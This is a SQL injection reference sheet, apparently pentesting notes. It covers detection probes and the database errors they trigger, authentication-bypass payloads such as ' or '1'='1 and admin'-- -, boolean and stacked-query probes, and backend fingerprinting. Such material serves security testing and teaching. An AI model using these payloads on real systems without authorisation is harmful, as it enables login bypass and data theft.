# SQLi Detection, Auth Bypass & Backend Fingerprinting

## Detection

Anywhere the app talks to a DB is a candidate: enumerate every input (including hidden POST fields, headers, cookies) and test each independently, one variable changed at a time.

```
' or ; or -- or /* */
```
A single quote or semicolon is the standard first probe:
```
Microsoft OLE DB Provider for ODBC Drivers error '80040e14'
[Microsoft][ODBC SQL Server Driver][SQL Server]Unclosed quotation mark before the...
```
Also try a string where a number is expected (type-conversion errors):
```
Microsoft OLE DB Provider for ODBC Drivers error '80040e07'
...Syntax error converting the varchar value 'test' to a column of data type int.
```
Check the full HTML/JS source, not just the rendered page — errors sometimes land in a comment or JS variable. No error at all, or a generic 500/custom page → fall back to blind techniques (`references/exploitation.md`) rather than error-based.

Injection classes: **inband** (result appears directly in the response —
easiest), **out-of-band** (result exfiltrated via a separate channel,
e.g. DNS/HTTP callback), **inferential/blind** (no data returned directly,
reconstruct byte-by-byte from true/false or timing signals).

## Classic Authentication Bypass

```
$username = 1' or '1' = '1
$password = 1' or '1' = '1
→ SELECT * FROM Users WHERE Username='1' OR '1' = '1' AND Password='1' OR '1' = '1'
```
With a known or likely user name, close the string and comment out the
password clause, to log in as that user instead of the first row:
```
$username = admin'-- -      (MySQL needs the space after --, and also takes admin'#)
```
Against a parenthesized/hashed query, close the parens and comment out
the rest:
```
$username = 1' or '1' = '1'))/*
$password = foo
→ SELECT * FROM Users WHERE ((Username='1' or '1' = '1'))/*') AND (Password=MD5('$password')))
```
If the app checks for exactly one returned row, force it with `LIMIT`:
```
$username = 1' or '1' = '1')) LIMIT 1/*
```

**SELECT-statement boolean probing**:
```
?id=10 AND 1=2    → false condition, compare response to baseline
?id=10 AND 1=1    → true condition, should match the normal id=10 response
```

**Stacked queries** (driver/DBMS-dependent — works on SQL Server/
PostgreSQL, generally *not* on MySQL client libraries):
```
?id=10; INSERT INTO users (…)
```


## Fingerprinting the Backend

Error text is the fastest signal:
```
MySQL:      "You have an error in your SQL syntax; check the manual..."
Oracle:     ORA-00933: SQL command not properly ended
SQL Server: "Unclosed quotation mark after the character string"
PostgreSQL: "ERROR: syntax error at or near..."
```
No error visible → try string concatenation syntax differences instead
(each DBMS is unique, so whichever form doesn't error confirms the
backend): MySQL `'test' 'ing'` (adjacent-string concat), SQL Server
`'test' + 'ing'` (`+` concat), Oracle/PostgreSQL `'test'||'ing'`.
